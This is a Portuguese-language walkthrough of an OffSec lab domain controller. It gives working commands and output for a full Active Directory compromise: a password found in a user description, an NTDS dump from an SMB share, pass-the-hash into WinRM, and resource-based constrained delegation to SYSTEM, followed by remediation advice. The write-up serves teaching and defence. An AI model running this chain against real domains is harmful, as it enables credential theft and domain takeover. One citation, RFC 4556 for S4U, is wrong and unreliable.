---
tags: [pentest, ctf, writeup, offsec, active-directory, smb, impacket, rbcd, kerberos]
alvo: "192.168.181.175"
hostname: "resourcedc.resourced.local"
plataforma: "OffSec"
servico: "SMB / Active Directory / RBCD"
cve: ""
nivel: "Intermediate"
status: "rooted"
data: "2026-10-08"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Resourced (192.168.181.175)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — nenhum arquivo externo criado; todos os passos usaram ferramentas do sistema (impacket, nxc, evil-winrm).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração AD e SMB](#fase-2--enumeração-ad-e-smb)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração (shell L.Livingstone)](#fase-4--pós-exploração-shell-llivingstone)
- [Fase 5 — Escalação de Privilégios (RBCD)](#fase-5--escalação-de-privilégios-rbcd)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → DC Windows (porta 88, 389, 445, 5985)
  → Enum4linux → usuário V.Ventz com senha na descrição AD
    → SMB share "Password Audit" → ntds.dit + SYSTEM
      → secretsdump → hash de L.Livingstone
        → Evil-WinRM com hash (WinRM) → shell como L.Livingstone
          → RBCD attack (addcomputer + rbcd write + getST impersonate)
            → impacket-psexec → NT AUTHORITY\SYSTEM no DC
```

**Resumo executivo:** O DC expõe um share SMB chamado "Password Audit" com um dump do NTDS (ntds.dit + SYSTEM), que contém hashes de todos os usuários do domínio. Com o hash de L.Livingstone (SysAdmin) é possível entrar via WinRM. L.Livingstone tem `GenericAll` sobre o objeto DC no AD, o que permite um ataque de Resource-Based Constrained Delegation (RBCD): criamos um computador no domínio, delegamos a ele permissão de impersonar qualquer usuário no DC, obtemos um ticket Kerberos como Administrator e executamos `psexec` como SYSTEM.

---

## Como pensar neste alvo

- **Observação inicial:** Várias portas clássicas de DC abertas (53, 88, 389, 445, 5985). É um Domain Controller. Atacar AD direto.
- **Restrição:** Não há serviço web público. O vetor é totalmente via AD/SMB/WinRM.
- **Pergunta ofensiva:** "Há shares SMB acessíveis com credenciais válidas? Há credenciais vazadas em descrições AD?"
- **Hipótese:** Enum4linux pode listar descrições de usuários sem autenticação (LDAP anônimo ou RPC null session).
- **Teste → resultado:** `enum4linux -a 192.168.181.175` retornou a lista de usuários com a descrição `V.Ventz: New-hired, reminder: HotelCalifornia194!` — senha em plaintext no campo Description do AD. Confirmado via `nxc smb` com acesso ao share "Password Audit".
- **Segunda pergunta:** "O ntds.dit extraído do share tem hashes válidos no alvo atual?"
- **Hipótese:** O dump pode ser antigo (auditoria). Algum usuário pode ter mantido a mesma senha.
- **Teste → resultado:** `nxc winrm` testando todos os hashes encontrou `L.Livingstone` com `(Pwn3d!)` — hash ainda válido.
- **Terceira pergunta:** "Com acesso como L.Livingstone, qual é o caminho para Domain Admin?"
- **Resultado:** L.Livingstone tem `GenericAll` sobre `RESOURCEDC$` no LDAP → permite escrever `msDS-AllowedToActOnBehalfOfOtherIdentity` → RBCD.

---

## Conceitos para iniciante total

### Credential em descrição AD (AD Description Password)

- **O que é:** Administradores às vezes colocam senhas temporárias ou lembretes no campo "Descrição" de contas de usuário no Active Directory.
- **Por que o bug existe:** O campo Description é visível para qualquer usuário do domínio (e muitas vezes via RPC/LDAP null session), mas não há aviso automático de que a informação é sensível.
- **Efeito prático:** Qualquer um que enumerar os usuários via `enum4linux`, `ldapsearch` ou `Get-ADUser` vê a senha em texto claro.
- **Analogia:** É como deixar a senha do cofre colada na porta do cofre — visível para quem passar.

### ntds.dit — o banco de dados do Active Directory

- **O que é:** Arquivo `ntds.dit` é o banco de dados principal do AD, armazenado no Domain Controller. Contém todos os objetos do domínio, incluindo hashes NTLM de todas as contas.
- **Por que é perigoso:** Combinado com a chave de boot do sistema (`SYSTEM` do registro), o `impacket-secretsdump` consegue extrair todos os hashes sem precisar de acesso ao DC em tempo real.
- **Efeito prático:** Equivale a ter acesso offline a todas as credenciais do domínio.
- **Analogia:** É o "livro de senhas" do castelo. Se alguém tirar uma cópia desse livro e tiver a chave (arquivo SYSTEM), pode ler todas as senhas.

### Pass-the-Hash (PtH)

- **O que é:** Técnica que usa o hash NTLM de um usuário no lugar da senha para autenticar em protocolos como SMB e WinRM.
- **Por que o bug existe:** O protocolo NTLM autentica baseado no hash, não na senha em texto claro. Quem tem o hash pode se passar pelo usuário sem nunca saber a senha real.
- **Efeito prático:** Com o hash de L.Livingstone obtido do ntds.dit, é possível abrir um shell WinRM sem quebrar a senha.
- **Analogia:** É como ter uma cópia da chave magnética de um hotel — você não sabe o código numérico, mas a porta abre mesmo assim.

### RBCD — Resource-Based Constrained Delegation

- **O que é:** Mecanismo do Kerberos que permite que um serviço A obtenha um ticket para acessar o serviço B em nome de outro usuário (impersonation). No RBCD, é o próprio recurso B que declara quem tem permissão de impersonar.
- **Por que o bug existe:** Se um atacante tem `GenericAll` ou `WriteProperty` sobre um objeto computador no AD, pode escrever o atributo `msDS-AllowedToActOnBehalfOfOtherIdentity` nesse objeto — adicionando um computador controlado pelo atacante à lista de "quem pode impersonar no DC".
- **Efeito prático:**
  1. Cria-se um computador falso no domínio (`ATTACKPC$`).
  2. Escreve-se que `ATTACKPC$` pode impersonar qualquer usuário no `RESOURCEDC$`.
  3. Usa-se `impacket-getST` para obter um ticket Kerberos como Administrator.
  4. Com esse ticket, acessa-se o DC como Administrator.
- **Analogia:** É como escrever seu próprio nome na lista de hóspedes VIP de um hotel — se você tiver caneta e acesso à lista (GenericAll), pode se adicionar e entrar pela entrada principal.

### S4U2Proxy / Service-for-User

- **O que é:** Extensão do Kerberos (RFC 4556) que permite a um serviço com delegação obter tickets de serviço em nome de outro usuário, sem que este usuário tenha se autenticado diretamente.
- **Efeito prático no ataque:** `impacket-getST -impersonate Administrator` usa S4U2Self (obtém um TGS para si mesmo como Administrator) + S4U2Proxy (converte em ticket para o serviço CIFS do DC).

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.181.175` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | `echo "192.168.181.175 resourcedc.resourced.local" \| sudo tee -a /etc/hosts` |
| Domínio | `resourced.local` |
| Ferramentas usadas | `nmap`, `enum4linux`, `nxc (netexec)`, `smbclient`, `impacket-secretsdump`, `impacket-addcomputer`, `impacket-rbcd`, `impacket-getST`, `impacket-psexec`, `impacket-smbclient`, `evil-winrm` |
| Wordlists | não usadas |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Identificar a superfície de ataque — quais portas respondem e se é um DC.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.181.175
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera |
| `-Pn` | Pula ICMP | DC pode bloquear ping |
| `-n` | Sem DNS | Evita atraso |

**Saída obtida:**

```
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
9389/tcp  open  adws
```

**O que observar:** Portas 53 (DNS), 88 (Kerberos), 389 (LDAP), 445 (SMB), 5985 (WinRM) — padrão claro de Domain Controller Windows. A porta 5985 (WinRM) estar aberta é relevante: se obtivermos credenciais válidas, podemos obter shell sem explorar vulnerabilidade no serviço.

**Decisão tomada:** É um DC. Partir para enumeração AD (enum4linux, SMB null session, LDAP).

### Etapa 2 — Versões e scripts nas portas principais

```bash
nmap -p53,88,135,139,389,445,464,636,3268,3269,3389,5985 -sC -sV -oN /tmp/nmap_192.168.181.175.txt 192.168.181.175
```

**Saída obtida (trecho relevante):**

```
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: resourced
|   NetBIOS_Domain_Name: resourced
|   NetBIOS_Computer_Name: RESOURCEDC
|   DNS_Domain_Name: resourced.local
|   DNS_Computer_Name: ResourceDC.resourced.local
|   DNS_Tree_Name: resourced.local
|   Product_Version: 10.0.17763
```

**O que observar:** RDP confirma domínio `resourced.local`, hostname `RESOURCEDC`, Windows 10.0.17763 (Server 2019). Adicionar ao `/etc/hosts`:

```bash
echo "192.168.181.175 resourcedc.resourced.local" | sudo tee -a /etc/hosts
```

---

## Fase 2 — Enumeração AD e SMB

### Enum4linux — listar usuários e descrições

**Hipótese/Objetivo:** Listar contas AD via RPC null session e verificar se há senhas expostas em descrições.

```bash
enum4linux -a 192.168.181.175
```

| Flag | O que faz |
|---|---|
| `-a` | Faz todas as enumerações padrão (usuários, grupos, shares, políticas) |

**Saída obtida (trecho relevante):**

```
index: 0xf6e RID: 0x453 acb: 0x00000210 Account: V.Ventz
  Name: (null)   Desc: New-hired, reminder: HotelCalifornia194!

index: 0xf6c RID: 0x451 acb: 0x00000210 Account: L.Livingstone
  Name: (null)   Desc: SysAdmin

index: 0xf6a RID: 0x44f acb: 0x00020010 Account: M.Mason
  Name: (null)   Desc: Ex IT admin
```

**O que observar:** `V.Ventz` tem a senha `HotelCalifornia194!` no campo Description. Este é o foothold inicial. `L.Livingstone` é SysAdmin — alvo de interesse para o próximo passo.

### Verificar shares SMB com V.Ventz

```bash
nxc smb 192.168.181.175 -u V.Ventz -p 'HotelCalifornia194!' --shares
```

**Saída obtida:**

```
SMB  192.168.181.175  445  RESOURCEDC  [+] resourced.local\V.Ventz:HotelCalifornia194!
SMB  192.168.181.175  445  RESOURCEDC  Share           Permissions  Remark
SMB  192.168.181.175  445  RESOURCEDC  -----           -----------  ------
SMB  192.168.181.175  445  RESOURCEDC  ADMIN$                       Remote Admin
SMB  192.168.181.175  445  RESOURCEDC  C$                           Default share
SMB  192.168.181.175  445  RESOURCEDC  IPC$            READ         Remote IPC
SMB  192.168.181.175  445  RESOURCEDC  NETLOGON        READ         Logon server share
SMB  192.168.181.175  445  RESOURCEDC  Password Audit  READ
SMB  192.168.181.175  445  RESOURCEDC  SYSVOL          READ         Logon server share
```

**O que observar:** Share "Password Audit" acessível com leitura. Nome sugere um dump de auditoria de senhas — provável ntds.dit.

### Baixar ntds.dit e SYSTEM do share

```bash
smbclient "//192.168.181.175/Password Audit" -U 'V.Ventz%HotelCalifornia194!' \
  -c 'prompt off; cd "Active Directory"; lcd /tmp/resourced; mget ntds.dit'

smbclient "//192.168.181.175/Password Audit" -U 'V.Ventz%HotelCalifornia194!' \
  -c 'prompt off; cd registry; lcd /tmp/resourced; mget SYSTEM'
```

**Estrutura do share:**

```
Password Audit/
├── Active Directory/
│   ├── ntds.dit    (24 MB — banco AD)
│   └── ntds.jfm
└── registry/
    ├── SECURITY    (64 KB)
    └── SYSTEM      (16 MB — chave de boot)
```

**Por que precisamos do SYSTEM:** O ntds.dit está criptografado com uma chave derivada do boot key do Windows, armazenada no hive SYSTEM do registro. Sem ele, os hashes não podem ser extraídos.

### Extrair hashes com secretsdump

```bash
impacket-secretsdump -ntds /tmp/resourced/ntds.dit -system /tmp/resourced/SYSTEM LOCAL
```

| Argumento | O que faz |
|---|---|
| `-ntds` | Caminho para o ntds.dit |
| `-system` | Caminho para o hive SYSTEM (contém a boot key) |
| `LOCAL` | Modo offline — não conecta ao DC |

**Saída obtida:**

```
[*] Target system bootKey: 0x6f961da31c7ffaf16683f78e04c3e03d
[*] PEK # 0 found and decrypted: 9298735ba0d788c4fc05528650553f94

Administrator:500:aad3b435b51404eeaad3b435b51404ee:12579b1666d4ac10f0f59f300776495f:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
RESOURCEDC$:1000:aad3b435b51404eeaad3b435b51404ee:9ddb6f4d9d01fedeb4bccfb09df1b39d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3004b16f88664fbebfcb9ed272b0565b:::
M.Mason:1103:aad3b435b51404eeaad3b435b51404ee:3105e0f6af52aba8e11d19f27e487e45:::
K.Keen:1104:aad3b435b51404eeaad3b435b51404ee:204410cc5a7147cd52a04ddae6754b0c:::
L.Livingstone:1105:aad3b435b51404eeaad3b435b51404ee:19a3a7550ce8c505c2d46b5e39d6f808:::
J.Johnson:1106:aad3b435b51404eeaad3b435b51404ee:3e028552b946cc4f282b72879f63b726:::
V.Ventz:1107:aad3b435b51404eeaad3b435b51404ee:913c144caea1c0a936fd1ccb46929d3c:::
S.Swanson:1108:aad3b435b51404eeaad3b435b51404ee:bd7c11a9021d2708eda561984f3c8939:::
P.Parker:1109:aad3b435b51404eeaad3b435b51404ee:980910b8fc2e4fe9d482123301dd19fe:::
R.Robinson:1110:aad3b435b51404eeaad3b435b51404ee:fea5a148c14cf51590456b2102b29fac:::
D.Durant:1111:aad3b435b51404eeaad3b435b51404ee:08aca8ed17a9eec9fac4acdcb4652c35:::
G.Goldberg:1112:aad3b435b51404eeaad3b435b51404ee:62e16d17c3015c47b4d513e65ca757a2:::
```

**Formato do hash:** `usuario:RID:LM_hash:NT_hash:::` — o campo útil é o NT hash (4º campo).

### Testar hashes válidos no WinRM

```bash
nxc winrm 192.168.181.175 -u L.Livingstone -H 19a3a7550ce8c505c2d46b5e39d6f808
```

**Saída obtida:**

```
WINRM  192.168.181.175  5985  RESOURCEDC  [+] resourced.local\L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808 (Pwn3d!)
```

**O que significa `(Pwn3d!)`:** O hash é válido E o usuário tem permissão de usar WinRM — podemos abrir shell interativo.

---

## Fase 3 — Exploração / Foothold

### Login via Evil-WinRM com Pass-the-Hash

```bash
evil-winrm -i 192.168.181.175 -u L.Livingstone -H "19a3a7550ce8c505c2d46b5e39d6f808"
```

| Argumento | O que faz |
|---|---|
| `-i` | IP do alvo |
| `-u` | Nome do usuário |
| `-H` | NT hash (Pass-the-Hash) |

**Saída obtida:**

```
Evil-WinRM shell v4.x
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\L.Livingstone\Documents>
```

### Flag de usuário

```powershell
type C:\Users\L.Livingstone\Desktop\local.txt
```

```
6d2d33ee8ea6f2894f9427714294b3d9
```

---

## Fase 4 — Pós-exploração (shell L.Livingstone)

### Contexto do usuário

```powershell
whoami
# resourced\l.livingstone

whoami /priv
# SeChangeNotifyPrivilege     Bypass traverse checking  Enabled
# (sem SeImpersonatePrivilege — não há PrintSpoofer aqui)
```

### Análise via BloodHound / LDAP

Ao examinar as permissões AD de L.Livingstone sobre o objeto `RESOURCEDC$`, verificamos que o usuário possui `GenericAll` — controle total sobre o objeto computador do DC. Isso abre o caminho para o ataque RBCD.

**Por que GenericAll sobre o DC é crítico:**

`GenericAll` inclui `WriteProperty`, que permite escrever qualquer atributo LDAP do objeto — incluindo `msDS-AllowedToActOnBehalfOfOtherIdentity`, o atributo que controla quais contas podem impersonar usuários no DC via Kerberos S4U2Proxy.

---

## Fase 5 — Escalação de Privilégios (RBCD)

O ataque RBCD tem 4 etapas executadas a partir da máquina atacante (Kali):

### Etapa 1 — Criar um computador no domínio

**Por que:** Precisamos de um principal (conta de máquina) sob nosso controle para configurar como fonte da delegação. Qualquer usuário de domínio pode criar até 10 computadores por padrão (`ms-DS-MachineAccountQuota = 10`).

```bash
impacket-addcomputer resourced.local/l.livingstone \
  -dc-ip 192.168.181.175 \
  -hashes :19a3a7550ce8c505c2d46b5e39d6f808 \
  -computer-name 'ATTACKPC' \
  -computer-pass 'Attack123!'
```

| Argumento | O que faz |
|---|---|
| `resourced.local/l.livingstone` | Credencial de domínio (usuário autenticado) |
| `-hashes :NTHASH` | Pass-the-Hash para autenticar |
| `-computer-name` | Nome da conta de máquina a criar |
| `-computer-pass` | Senha da conta de máquina |

**Saída obtida:**

```
[*] Successfully added machine account ATTACKPC$ with password Attack123!.
```

### Etapa 2 — Configurar RBCD (escrever msDS-AllowedToActOnBehalfOfOtherIdentity)

**O que acontece:** Escrevemos no atributo `msDS-AllowedToActOnBehalfOfOtherIdentity` do objeto `RESOURCEDC$` que `ATTACKPC$` pode impersonar usuários nele.

```bash
impacket-rbcd \
  -dc-ip 192.168.181.175 \
  -delegate-to RESOURCEDC$ \
  -delegate-from ATTACKPC$ \
  -action write \
  -hashes :19a3a7550ce8c505c2d46b5e39d6f808 \
  resourced/l.livingstone
```

| Argumento | O que faz |
|---|---|
| `-delegate-to` | Objeto alvo onde escrevemos o atributo (o DC) |
| `-delegate-from` | Conta que receberá a delegação (nosso computador falso) |
| `-action write` | Escreve o atributo LDAP |

**Saída obtida:**

```
[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] ATTACKPC$ can now impersonate users on RESOURCEDC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     ATTACKPC$    (S-1-5-21-537427935-490066102-1511301751-4101)
```

### Etapa 3 — Obter ticket Kerberos como Administrator

**O que acontece:** `ATTACKPC$` usa S4U2Self para obter um TGS para si mesmo em nome do Administrator, depois S4U2Proxy para converter em um ticket de serviço CIFS para o DC — tudo sem conhecer a senha do Administrator.

```bash
cd /tmp/resourced
impacket-getST \
  -spn cifs/resourcedc.resourced.local \
  resourced/ATTACKPC\$:'Attack123!' \
  -impersonate Administrator \
  -dc-ip 192.168.181.175
```

| Argumento | O que faz |
|---|---|
| `-spn cifs/...` | Serviço alvo no DC (CIFS = acesso a arquivos/exec) |
| `resourced/ATTACKPC$:'Attack123!'` | Credencial do computador criado |
| `-impersonate Administrator` | Usuário a impersonar via S4U |

**Saída obtida:**

```
[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*]     Requesting S4U2self
[*]     Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache
```

O ticket foi salvo em `Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache`.

### Etapa 4 — Usar o ticket para obter shell SYSTEM

**Exportar a variável de ambiente que indica ao Kerberos qual ticket usar:**

```bash
export KRB5CCNAME=/tmp/resourced/Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache
```

**Executar psexec com autenticação Kerberos (sem senha):**

```bash
impacket-psexec -k -no-pass resourcedc.resourced.local -dc-ip 192.168.181.175
```

| Argumento | O que faz |
|---|---|
| `-k` | Usar Kerberos para autenticar |
| `-no-pass` | Não pedir senha (ticket está no ccache) |
| `resourcedc.resourced.local` | Nome FQDN do DC (deve bater com o SPN do ticket) |

**Saída obtida:**

```
[*] Requesting shares on resourcedc.resourced.local.....
[*] Found writable share ADMIN$
[*] Uploading file JipwpTdk.exe
[*] Opening SVCManager on resourcedc.resourced.local.....
[*] Creating service HVIH on resourcedc.resourced.local.....
[*] Starting service HVIH.....
Microsoft Windows [Version 10.0.17763.2145]
C:\Windows\system32> whoami
nt authority\system
```

### Flags

**Ler flags via impacket-smbclient (Kerberos):**

```bash
export KRB5CCNAME=/tmp/resourced/Administrator@cifs_resourcedc.resourced.local@RESOURCED.LOCAL.ccache

cat > /tmp/resourced/smb_cmds.txt << 'EOF'
use C$
cd Users\L.Livingstone\Desktop
get local.txt
cd \Users\Administrator\Desktop
get proof.txt
exit
EOF

impacket-smbclient -k -no-pass -inputfile /tmp/resourced/smb_cmds.txt resourcedc.resourced.local
```

**local.txt:**

```
6d2d33ee8ea6f2894f9427714294b3d9
```

**proof.txt:**

```
9bf763339e61a9a1295078ecffd6067a
```

---

## Alternativa visual com Burp Suite

**Não aplicável nesta máquina** — o ataque é inteiramente via AD/Kerberos, sem HTTP interceptável.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `impacket-secretsdump` retornou `[-] unpack requires a buffer of 4 bytes` | Arquivo SYSTEM baixado corrompido (transferência incompleta via heredoc do smbclient) | Usar `smbclient -c 'prompt off; mget SYSTEM'` em vez de heredoc |
| `evil-winrm` com hash do Administrator retornou `WinRMAuthorizationError` | Administrator pode estar configurado sem acesso WinRM no DC | Ignorar; usar ticket Kerberos via psexec |
| `impacket-wmiexec -k` retornou `KDC_ERR_PREAUTH_FAILED` | Ticket CIFS não é válido para WMI (SPN diferente) | Manter o psexec com `-k` que usa CIFS |
| `smbclient -k get local.txt /tmp/...` retornou `No such file or directory` | A impacket-smbclient interpreta o destino local de forma diferente | Usar `-inputfile` com comandos sem destino explícito — arquivo baixa no diretório atual |
| `/etc/hosts` sem `resourcedc.resourced.local` | Ticket Kerberos tem o FQDN; sem entrada no hosts, a resolução falha | `echo "192.168.181.175 resourcedc.resourced.local" \| sudo tee -a /etc/hosts` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Senha no campo Description do AD | Administrador usou campo visível para lembrete de senha temporária | Nunca usar campos de atributo AD para armazenar senhas; usar cofre de senhas (PAM/CyberArk) |
| ntds.dit acessível via share SMB sem restrição | Dump de auditoria deixado em share com permissão de leitura para usuários comuns | Nunca armazenar dumps AD em shares; se necessário, restringir a administradores específicos e deletar após auditoria |
| RBCD via GenericAll sobre DC | L.Livingstone (SysAdmin) tem controle total sobre o objeto do DC, desnecessariamente | Aplicar princípio do menor privilégio; SysAdmins não precisam de GenericAll sobre objetos de computador DC |
| MachineAccountQuota = 10 | Qualquer usuário do domínio pode criar até 10 contas de computador | Definir `ms-DS-MachineAccountQuota = 0` para bloquear criação por usuários não-privilegiados |

---

## Glossário

- **AD (Active Directory)** — serviço de diretório da Microsoft; banco de dados centralizado de usuários, computadores e políticas de um domínio Windows.
- **DC (Domain Controller)** — servidor que hospeda o AD e autentica usuários do domínio.
- **ntds.dit** — banco de dados principal do Active Directory; contém hashes NTLM de todas as contas.
- **NTLM hash** — hash da senha Windows (MD4 do Unicode da senha); usado para autenticação Pass-the-Hash.
- **Pass-the-Hash (PtH)** — técnica que autentica com o hash NTLM em vez da senha em texto claro.
- **WinRM** — Windows Remote Management; protocolo que permite shell remoto em Windows (porta 5985 HTTP, 5986 HTTPS).
- **KRB5CCNAME** — variável de ambiente que aponta para o arquivo de cache de tickets Kerberos (`.ccache`).
- **RBCD (Resource-Based Constrained Delegation)** — variante de delegação Kerberos onde o recurso alvo controla quem pode impersonar usuários nele.
- **S4U2Self / S4U2Proxy** — extensões Kerberos para delegation: Self obtém TGS para si mesmo como outro usuário; Proxy converte em ticket para serviço alvo.
- **msDS-AllowedToActOnBehalfOfOtherIdentity** — atributo LDAP que lista quais contas podem impersonar usuários num computador (RBCD).
- **GenericAll** — ACL do AD que representa controle total sobre um objeto (ler, escrever, deletar, modificar permissões).
- **MachineAccountQuota** — número máximo de contas de computador que um usuário comum pode criar no domínio.
- **SPN (Service Principal Name)** — identificador único de uma instância de serviço no AD (ex: `cifs/resourcedc.resourced.local`).
- **ccache** — arquivo de cache de tickets Kerberos; o impacket usa variável `KRB5CCNAME` para localizá-lo.
- **impacket-psexec** — ferramenta do Impacket que abre shell remoto no Windows via SMB/CIFS, criando um serviço temporário.
- **enum4linux** — ferramenta de enumeração de domínios Windows via SMB/RPC.
- **nxc (netexec)** — fork mantido do CrackMapExec; testa credenciais e enumera via SMB, WinRM, LDAP.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Enum4linux: descrições de usuários AD inspecionadas
- [x] Credencial encontrada testada imediatamente via nxc
- [x] Share SMB suspeito acessado e conteúdo baixado
- [x] ntds.dit + SYSTEM extraídos e hashes obtidos offline
- [x] Todos os hashes testados via WinRM (nxc winrm)
- [x] `/etc/hosts` atualizado com FQDN antes de usar Kerberos
- [x] RBCD: computador criado, delegação escrita, ticket obtido
- [x] Flags localizadas e conteúdo lido

---

## Cadeia de exploração resumida

```
nmap -p- → DC (88, 389, 445, 5985)
  → enum4linux → V.Ventz:HotelCalifornia194! (Description AD)
    → nxc smb -u V.Ventz → share "Password Audit" (READ)
      → smbclient → ntds.dit + SYSTEM
        → impacket-secretsdump LOCAL → L.Livingstone:19a3a7550ce8c505c2d46b5e39d6f808
          → nxc winrm → (Pwn3d!)
            → evil-winrm -H → shell L.Livingstone → local.txt
              → L.Livingstone tem GenericAll sobre RESOURCEDC$
                → impacket-addcomputer → ATTACKPC$
                  → impacket-rbcd write → ATTACKPC$ delega em RESOURCEDC$
                    → impacket-getST -impersonate Administrator → .ccache
                      → KRB5CCNAME=... impacket-psexec -k → NT AUTHORITY\SYSTEM
                        → proof.txt
```
